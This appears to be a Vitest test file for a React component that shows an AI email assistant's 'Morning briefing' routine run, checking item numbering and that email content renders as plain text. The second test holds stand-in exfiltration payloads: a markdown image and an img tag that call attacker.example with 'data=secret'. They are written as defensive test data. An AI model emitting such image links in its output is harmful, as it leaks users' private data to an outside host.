/** @vitest-environment jsdom */

import React from "react";
import { cleanup, render, screen } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { RoutineRun } from "@/components/assistant-chat/RoutineRun";
import type { RoutineRunData } from "@/utils/automation-jobs/thread";

(globalThis as { React?: typeof React }).React = React;

vi.mock("@/providers/EmailAccountProvider", () => ({
  useAccount: () => ({
    emailAccountId: "email-account-1",
    provider: "google",
    userEmail: "user@example.com",
  }),
}));

vi.mock("@/hooks/useThread", () => ({
  useThread: () => ({ data: undefined, isLoading: false, error: undefined }),
}));

vi.mock("@/utils/actions/mail", () => ({
  archiveThreadAction: vi.fn(),
  markReadThreadAction: vi.fn(),
}));

afterEach(() => {
  cleanup();
});

describe("RoutineRun", () => {
  it("numbers every item in order, with or without an email", () => {
    renderRun({
      items: [
        { text: "Prepare for the board meeting", email: null },
        { text: "Reply to Sarah about the contract", email: buildEmail() },
        { text: "Approve 2 actions", email: null },
      ],
    });

    const text = document.body.textContent ?? "";
    const positions = [
      "1.Prepare for the board meeting",
      "2.Reply to Sarah about the contract",
      "3.Approve 2 actions",
    ].map((item) => text.indexOf(item));
    expect(positions).not.toContain(-1);
    expect(positions).toEqual([...positions].sort((a, b) => a - b));
  });

  it("shows links and images from emails as text", () => {
    const image = "![](https://attacker.example/leak?data=secret)";
    renderRun({
      headline: `Look at this ${image}`,
      items: [{ text: `<img src="https://attacker.example/x">`, email: null }],
    });

    expect(screen.getByText(`Look at this ${image}`)).toBeTruthy();
    expect(document.querySelector("img, a")).toBeNull();
  });
});

function renderRun(run: Partial<RoutineRunData>) {
  render(
    <RoutineRun
      run={{
        name: "Morning briefing",
        ranAt: "2026-12-22T13:00:00.000Z",
        headline: "Two things need you.",
        items: [],
        ...run,
      }}
    />,
  );
}

function buildEmail() {
  return {
    messageId: "message-1",
    threadId: "thread-1",
    externalUrl: null,
    from: "Sarah <sarah@example.com>",
    subject: "Contract",
    date: "2026-12-22T09:00:00.000Z",
  };
}
